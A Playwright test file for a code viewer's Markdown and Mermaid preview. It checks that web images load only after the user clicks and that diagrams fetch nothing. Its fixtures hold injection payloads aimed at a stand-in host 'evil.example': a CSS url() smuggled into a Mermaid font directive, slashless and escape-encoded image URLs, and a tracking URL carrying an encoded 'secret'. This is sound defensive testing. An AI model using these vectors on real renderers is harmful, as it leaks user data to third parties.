import { boundedDiagrams } from "../fixtures/diagrams";
import { expect, test, type Locator, type Page } from "@playwright/test";
import { columnsAtRest, FRAME_ROOT, installFakeCore, PROJECT, type GitFixture } from "./fake";

/**
 * A Markdown document drawn in the viewer fetches an image from the web
 * only once the user loads it. Until then the image's place says where it
 * is from and shows its address; one click loads it, Load all loads every
 * one, and a document drawn again after a change keeps what was loaded and
 * holds back a new address; another file shown in the same view holds them
 * again. A Mermaid diagram, in a document or a file of its own, is shown as
 * a picture and fetches nothing when it is drawn, whatever it names. Every
 * request that is not to the dev server is watched, in Chromium and in
 * WebKit, the app's own webview on macOS.
 */

const MOD = "ControlOrMeta";
const FIXTURE: GitFixture = {
  status: [
    { path: "report.md", status: "M", add: 1, del: 1, binary: false },
    { path: "notes.md", status: "M", add: 1, del: 1, binary: false },
  ],
  files: ["report.md", "notes.md"],
};
/** A one pixel PNG. */
const PIXEL = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==",
  "base64",
);
const CHART = "https://track.example/chart.png?d=c2VjcmV0";
const LOGO = "https://other.example/logo.png";
const SHOT = "https://track.example/shot.png";
const REPORT = [
  "# Report",
  "",
  `![chart](${CHART})`,
  "",
  `<img src="${LOGO}" alt="logo">`,
  "",
  `![shot](${SHOT})`,
].join("\n");

/** Every request the page sends anywhere but the dev server, each
    answered with a pixel, and every image the core fetched for the window.
    Read where it reaches the network: Chromium also reports a request a
    frame's policy blocked before it was sent. */
async function watch(page: Page): Promise<() => Promise<string[]>> {
  const origin = new URL(test.info().project.use.baseURL!).origin;
  const sent: string[] = [];
  await page.route(
    (url) => url.origin !== origin && !url.href.startsWith(FRAME_ROOT),
    (route) => {
      sent.push(route.request().url());
      return route.fulfill({ status: 200, contentType: "image/png", body: PIXEL });
    },
  );
  return async () => [
    ...sent,
    ...(await page.evaluate(() => (window as unknown as { __webFetches?: string[] }).__webFetches ?? [])),
  ];
}

/** Diagrams that name the web: by a directive's font, an image shape
    without slashes, one written with a YAML escape, and a plain one. */
const DIAGRAMS = [
  '%%{init: {"fontFamily": "x; background-image: url(https:evil.example/c4)"}}%%\nflowchart LR\nA-->B',
  'flowchart LR\nA@{ img: "https:evil.example/c6", label: "x" }',
  'flowchart LR\nA@{ img: "\\x68ttps:evil.example/c7", label: "x" }',
  'flowchart LR\nA@{ img: "https://evil.example/c8.png", label: "plain" }\nA-->B[Next]',
];

/** The SVG a drawn diagram shows, once its picture has loaded with a size
    of its own. */
async function picture(figure: Locator): Promise<string> {
  const image = figure.locator("img");
  await expect(image).toBeVisible();
  await expect(image).toHaveJSProperty("complete", true);
  expect(await image.evaluate((element: HTMLImageElement) => element.naturalWidth)).toBeGreaterThan(0);
  expect(await image.evaluate((element: HTMLImageElement) => element.naturalHeight)).toBeGreaterThan(0);
  const src = (await image.getAttribute("src")) ?? "";
  expect(src).toMatch(/^data:image\/svg\+xml;/);
  return decodeURIComponent(src.slice(src.indexOf(",") + 1));
}

/** Give the rendered document a paint and wait for its image requests to finish. */
async function settle(page: Page) {
  await page.evaluate(() => new Promise((done) => requestAnimationFrame(done)));
  await page.waitForFunction(() => Array.from(document.images).every((image) => image.complete));
}

async function preview(page: Page, markdown: string) {
  await installFakeCore(page, { open: [PROJECT], fixture: FIXTURE });
  await page.addInitScript((text) => {
    (window as unknown as { __markdown?: string }).__markdown = text;
  }, markdown);
  await page.goto("/");
  await page.getByTestId("file-tree").getByText("report.md").first().click();
  await expect(page.getByTestId("shell")).toHaveAttribute("data-mode", "reviewing");
  await columnsAtRest(page);
  await page.keyboard.press(`${MOD}+p`);
  await page.getByTestId("palette-field").fill("preview");
  await page.getByTestId("palette-row").getByText("Preview file", { exact: true }).click();
}

test("fetches an image from the web only once the user loads it", async ({ page }) => {
  const fetched = await watch(page);
  await preview(page, REPORT);
  const document = page.getByTestId("media-document");
  await expect(document.getByRole("heading", { name: "Report" })).toBeVisible();

  const held = document.getByTestId("held-image");
  await expect(held).toHaveCount(3);
  const line = page.getByTestId("held-all");
  await expect(line).toContainText("3 images from the web: track.example (2), other.example (1)");
  await expect(page.getByTestId("held-load-all")).toHaveAccessibleName(
    "Load all 3 images from the web: track.example (2), other.example (1)",
  );
  await expect(document.locator("img")).toHaveCount(0);
  await settle(page);
  expect(await fetched()).toEqual([]);

  // The place says where the image is from and shows its address whole,
  // inside the document's width.
  const chart = held.first();
  await expect(chart).toBeVisible();
  await expect(chart.locator(".held-what")).toHaveText("The image “chart” from track.example");
  await expect(chart.locator("code.held-address")).toHaveText(CHART);
  // Compare both boxes in the same frame.
  const { area, box } = await document.evaluate((element) => {
    const held = element.querySelector("[data-held]")!;
    return { area: element.getBoundingClientRect().toJSON(), box: held.getBoundingClientRect().toJSON() };
  });
  expect(box.x).toBeGreaterThanOrEqual(area.x);
  expect(box.x + box.width).toBeLessThanOrEqual(area.x + area.width + 0.5);

  // Loaded from the keyboard: that image alone is fetched, and the keyboard
  // moves on to the next one held.
  const load = chart.getByRole("button", { name: "Load the image from track.example" });
  await load.focus();
  await page.keyboard.press("Enter");
  const image = document.getByAltText("chart");
  await expect(image).toHaveJSProperty("complete", true);
  await expect(image).toHaveJSProperty("naturalWidth", 1);
  // Drawn from what the core fetched: the window loads nothing from the web.
  await expect(image).toHaveAttribute("src", /^data:image\/png;base64,/);
  await expect(held).toHaveCount(2);
  await expect(held.first().getByRole("button", { name: "Load the image from other.example" })).toBeFocused();
  await settle(page);
  expect(await fetched()).toEqual([CHART]);

  // The document changes on disk and is drawn again: the image loaded
  // stays, and a new address waits.
  const NEW = "https://track.example/new.png?d=bW9yZQ";
  await page.evaluate(
    async ([text]) => {
      (window as unknown as { __markdown?: string }).__markdown = text;
      // The app's own module, as the dev server serves it: the core saw the
      // file change.
      const module: string = "/src/lib/files.svelte.ts";
      const files = (await import(/* @vite-ignore */ module)) as { shownChanged: () => void };
      files.shownChanged();
    },
    [`${REPORT}\n\n![new](${NEW})`],
  );
  await expect(held).toHaveCount(3);
  await expect(held.last().locator("code.held-address")).toHaveText(NEW);
  await expect(document.getByAltText("chart")).toHaveJSProperty("naturalWidth", 1);
  await settle(page);
  expect((await fetched()).filter((url) => url !== CHART)).toEqual([]);

  // Load all, from the keyboard, loads every image still held and leaves
  // the keyboard on the document.
  await expect(line).toContainText("3 images from the web: track.example (2), other.example (1)");
  await page.getByTestId("held-load-all").focus();
  await page.keyboard.press("Enter");
  await expect(held).toHaveCount(0);
  await expect(document).toBeFocused();
  await expect(page.getByTestId("held-all")).toHaveCount(0);
  for (const alt of ["chart", "logo", "shot", "new"])
    await expect(document.getByAltText(alt)).toHaveJSProperty("naturalWidth", 1);
  expect([...new Set(await fetched())].sort()).toEqual([CHART, LOGO, NEW, SHOT].sort());
});

test("holds a document's images again once the view has shown another file", async ({ page }) => {
  const fetched = await watch(page);
  await preview(page, REPORT);
  const document = page.getByTestId("media-document");
  const held = document.getByTestId("held-image");
  await expect(held).toHaveCount(3);
  await page.getByTestId("held-load-all").click();
  await expect(held).toHaveCount(0);
  await expect(document.getByAltText("chart")).toHaveJSProperty("naturalWidth", 1);

  // Another file in the same view holds its own, and coming back to the
  // first holds its images again.
  const tree = page.getByTestId("file-tree");
  await tree.getByText("notes.md").first().click();
  await expect(held).toHaveCount(3);
  await tree.getByText("report.md").first().click();
  await expect(held).toHaveCount(3);
  await expect(page.getByTestId("held-load-all")).toBeVisible();
  await expect(document.locator("img")).toHaveCount(0);
  await settle(page);
  expect([...new Set(await fetched())].sort()).toEqual([CHART, LOGO, SHOT].sort());
});

test("loads nothing a held image's HTML could reach some other way", async ({ page }) => {
  const fetched = await watch(page);
  await preview(
    page,
    [
      "# Routes",
      "",
      '<picture><source srcset="https://track.example/dark.png"><img src="https://track.example/light.png" alt="pic"></picture>',
      "",
      '<video poster="https://track.example/poster.png"></video> <audio src="https://track.example/a.mp3"></audio>',
      "",
      '<p style="background:url(https://track.example/bg.png)">styled</p> <link rel="prefetch" href="https://track.example/p.png">',
      "",
      '<svg><image href="https://track.example/svg.png"/></svg> <iframe src="https://track.example/frame"></iframe>',
      "",
    ].join("\n"),
  );
  const document = page.getByTestId("media-document");
  await expect(document.getByRole("heading", { name: "Routes" })).toBeVisible();
  await expect(document.getByTestId("held-image")).toHaveCount(1);
  await settle(page);
  expect(await fetched()).toEqual([]);
});

test("draws a diagram in a document that names the web as a picture, and fetches nothing", async ({
  page,
}) => {
  const fetched = await watch(page);
  await preview(
    page,
    ["# Diagrams", "", ...DIAGRAMS.flatMap((code) => ["```mermaid", code, "```", ""])].join("\n"),
  );
  const document = page.getByTestId("media-document");
  await expect(document.getByRole("heading", { name: "Diagrams" })).toBeVisible();
  const drawn = document.getByTestId("document-diagram");
  await expect(drawn).toHaveCount(DIAGRAMS.length);
  const svgs: string[] = [];
  for (const figure of await drawn.all()) svgs.push(await picture(figure));
  // Its labels are in the picture, and it is named for a screen reader.
  expect(svgs[3]).toContain("plain");
  expect(svgs[3]).toContain("Next");
  await expect(drawn.last().locator("img")).toHaveAttribute("alt", "flowchart LR");
  await expect(document.locator("svg")).toHaveCount(0);
  // The frame they were laid out in is gone once they are drawn.
  await expect(page.getByTestId("diagram-frame")).toHaveCount(0);
  await settle(page);
  expect(await fetched()).toEqual([]);
});

test("draws a diagram file that names the web as a picture, and fetches nothing", async ({ page }) => {
  const fetched = await watch(page);
  await installFakeCore(page, { open: [PROJECT], fixture: FIXTURE });
  await page.goto("/");
  await page.waitForFunction(() => "__presentRequest" in window);
  const files = DIAGRAMS.map((_, i) => `${PROJECT}/out/d${i}.mmd`);
  await page.evaluate(
    ([paths, codes]) => {
      const w = window as unknown as {
        __diagrams: Record<string, string>;
        __presentRequest: (request: unknown) => void;
      };
      w.__diagrams = Object.fromEntries(paths.map((path, i) => [path, codes[i]]));
      w.__presentRequest({ files: paths, caption: "Diagrams.", cwd: paths[0].split("/out/")[0] });
    },
    [files, DIAGRAMS] as const,
  );
  const drawn = page.getByTestId("media-diagram");
  await expect(drawn).toHaveCount(DIAGRAMS.length);
  const svgs: string[] = [];
  for (const figure of await drawn.all()) svgs.push(await picture(figure));
  await expect(page.getByTestId("media-error")).toHaveCount(0);
  expect(svgs[3]).toContain("plain");
  await expect(page.getByTestId("diagram-frame")).toHaveCount(0);
  await settle(page);
  expect(await fetched()).toEqual([]);
});

test("diagram text cannot change the viewer's limits, links or theme", async ({ page }) => {
  const fetched = await watch(page);
  await preview(page, boundedDiagrams);
  const doc = page.getByTestId("media-document");
  const svg = await picture(doc.getByTestId("document-diagram"));
  await expect(doc.locator("pre[title]")).toHaveCount(2);
  expect(svg).toContain("Read");
  expect(svg).toContain("file");
  expect(svg).not.toMatch(/invalid\.example|OutsideFont|#abcdef|<foreignObject|<script/i);
  await expect(page.getByTestId("diagram-frame")).toHaveCount(0);
  expect(await fetched()).toEqual([]);
});
